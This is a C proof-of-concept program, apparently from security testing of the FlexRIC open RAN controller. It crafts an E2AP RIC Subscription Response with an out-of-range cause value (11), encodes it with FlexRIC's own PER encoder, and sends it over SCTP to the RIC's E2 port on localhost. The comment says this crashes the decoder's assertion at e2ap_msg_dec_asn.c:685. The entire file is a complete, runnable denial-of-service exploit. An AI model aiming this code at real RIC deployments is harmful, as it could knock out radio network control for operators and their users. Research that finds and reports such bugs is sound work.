/* PB1-SIM-002 v2: Crash at e2ap_msg_dec_asn.c:685
 * Uses FlexRIC's own e2ap_encode function to produce PER bytes guaranteed
 * compatible with the RIC's decoder. Sends a RIC Subscription Response with
 * a not-admitted action having cause.ricRequest = 11, exceeding assert(< 11).
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>

#include "E2AP-PDU.h"
#include "SuccessfulOutcome.h"
#include "RICsubscriptionResponse.h"
#include "ProtocolIE-SingleContainer.h"
#include "RICaction-Admitted-Item.h"
#include "RICaction-NotAdmitted-Item.h"
#include "Cause.h"

#define E2AP_PPID 18

int main(void) {
    /* Build the PDU */
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_successfulOutcome;

    SuccessfulOutcome_t *so = calloc(1, sizeof(*so));
    pdu.choice.successfulOutcome = so;
    so->procedureCode = 8; /* ProcedureCode_id_RICsubscription */
    so->criticality = Criticality_reject;
    so->value.present = SuccessfulOutcome__value_PR_RICsubscriptionResponse;

    RICsubscriptionResponse_t *resp = &so->value.choice.RICsubscriptionResponse;

    /* IE 1: RICrequestID (id=29, crit=reject) */
    RICsubscriptionResponse_IEs_t *ie1 = calloc(1, sizeof(*ie1));
    ie1->id = 29; /* ProtocolIE_ID_id_RICrequestID */
    ie1->criticality = Criticality_reject;
    ie1->value.present = RICsubscriptionResponse_IEs__value_PR_RICrequestID;
    ie1->value.choice.RICrequestID.ricRequestorID = 1021;
    ie1->value.choice.RICrequestID.ricInstanceID = 0;
    ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie1);

    /* IE 2: RANfunctionID (id=5, crit=reject) */
    RICsubscriptionResponse_IEs_t *ie2 = calloc(1, sizeof(*ie2));
    ie2->id = 5; /* ProtocolIE_ID_id_RANfunctionID */
    ie2->criticality = Criticality_reject;
    ie2->value.present = RICsubscriptionResponse_IEs__value_PR_RANfunctionID;
    ie2->value.choice.RANfunctionID = 2;
    ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie2);

    /* IE 3: RICaction-Admitted-List (id=17, crit=reject, 1 item) */
    RICsubscriptionResponse_IEs_t *ie3 = calloc(1, sizeof(*ie3));
    ie3->id = 17; /* ProtocolIE_ID_id_RICactions_Admitted */
    ie3->criticality = Criticality_reject;
    ie3->value.present = RICsubscriptionResponse_IEs__value_PR_RICaction_Admitted_List;

    RICaction_Admitted_ItemIEs_t *adm = calloc(1, sizeof(*adm));
    adm->id = 14; /* ProtocolIE_ID_id_RICaction_Admitted_Item */
    adm->criticality = Criticality_ignore;
    adm->value.present = RICaction_Admitted_ItemIEs__value_PR_RICaction_Admitted_Item;
    adm->value.choice.RICaction_Admitted_Item.ricActionID = 0;
    ASN_SEQUENCE_ADD(&ie3->value.choice.RICaction_Admitted_List.list, adm);
    ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie3);

    /* IE 4: RICaction-NotAdmitted-List (id=18, crit=reject, 1 item) */
    RICsubscriptionResponse_IEs_t *ie4 = calloc(1, sizeof(*ie4));
    ie4->id = 18; /* ProtocolIE_ID_id_RICactions_NotAdmitted */
    ie4->criticality = Criticality_reject;
    ie4->value.present = RICsubscriptionResponse_IEs__value_PR_RICaction_NotAdmitted_List;

    RICaction_NotAdmitted_ItemIEs_t *nadm = calloc(1, sizeof(*nadm));
    nadm->id = 15; /* ProtocolIE_ID_id_RICaction_NotAdmitted_Item */
    nadm->criticality = Criticality_ignore;
    nadm->value.present = RICaction_NotAdmitted_ItemIEs__value_PR_RICaction_NotAdmitted_Item;
    nadm->value.choice.RICaction_NotAdmitted_Item.ricActionID = 1;
    nadm->value.choice.RICaction_NotAdmitted_Item.cause.present = Cause_PR_ricRequest;
    /* Value 11 = control_failed_to_execute, exceeds assert(< 11) at line 685 */
    nadm->value.choice.RICaction_NotAdmitted_Item.cause.choice.ricRequest = 11;

    ASN_SEQUENCE_ADD(&ie4->value.choice.RICaction_NotAdmitted_List.list, nadm);
    ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie4);

    /* Encode to PER */
    uint8_t buf[4096];
    asn_enc_rval_t er = asn_encode_to_buffer(NULL, ATS_ALIGNED_BASIC_PER,
                                              &asn_DEF_E2AP_PDU, &pdu,
                                              buf, sizeof(buf));
    if (er.encoded < 0) {
        fprintf(stderr, "PER encode failed at %s\n", er.failed_type ? er.failed_type->name : "?");
        /* Try constraint check */
        char errbuf[256];
        size_t errlen = sizeof(errbuf);
        int chk = asn_check_constraints(&asn_DEF_E2AP_PDU, &pdu, errbuf, &errlen);
        if (chk) fprintf(stderr, "Constraint: %s\n", errbuf);
        return 1;
    }
    size_t n = (er.encoded + 7) / 8;
    printf("PER encoded %zu bytes\n", n);

    /* Verify by round-tripping */
    E2AP_PDU_t *dec = NULL;
    asn_dec_rval_t dr = asn_decode(NULL, ATS_ALIGNED_BASIC_PER,
                                    &asn_DEF_E2AP_PDU, (void **)&dec,
                                    buf, n);
    if (dr.code != RC_OK) {
        fprintf(stderr, "Round-trip decode FAILED (code=%d consumed=%zu)\n",
                dr.code, dr.consumed);
        return 1;
    }
    printf("Round-trip OK, consumed=%zu\n", dr.consumed);
    ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, dec);

    /* Write PER to file for debugging */
    FILE *fp = fopen("/tmp/pb1_002_crafted.per", "wb");
    if (fp) { fwrite(buf, 1, n, fp); fclose(fp); }

    /* Send via SCTP */
    int fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
    if (fd < 0) { perror("socket"); return 1; }

    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(36421);
    inet_pton(AF_INET, "127.0.0.1", &addr.sin_addr);

    if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect"); close(fd); return 1;
    }
    printf("Connected to RIC E2 port\n");

    int ret = sctp_sendmsg(fd, buf, n, NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    if (ret < 0) { perror("sctp_sendmsg"); close(fd); return 1; }
    printf("Sent %d bytes\n", ret);

    usleep(2000000);
    close(fd);
    return 0;
}
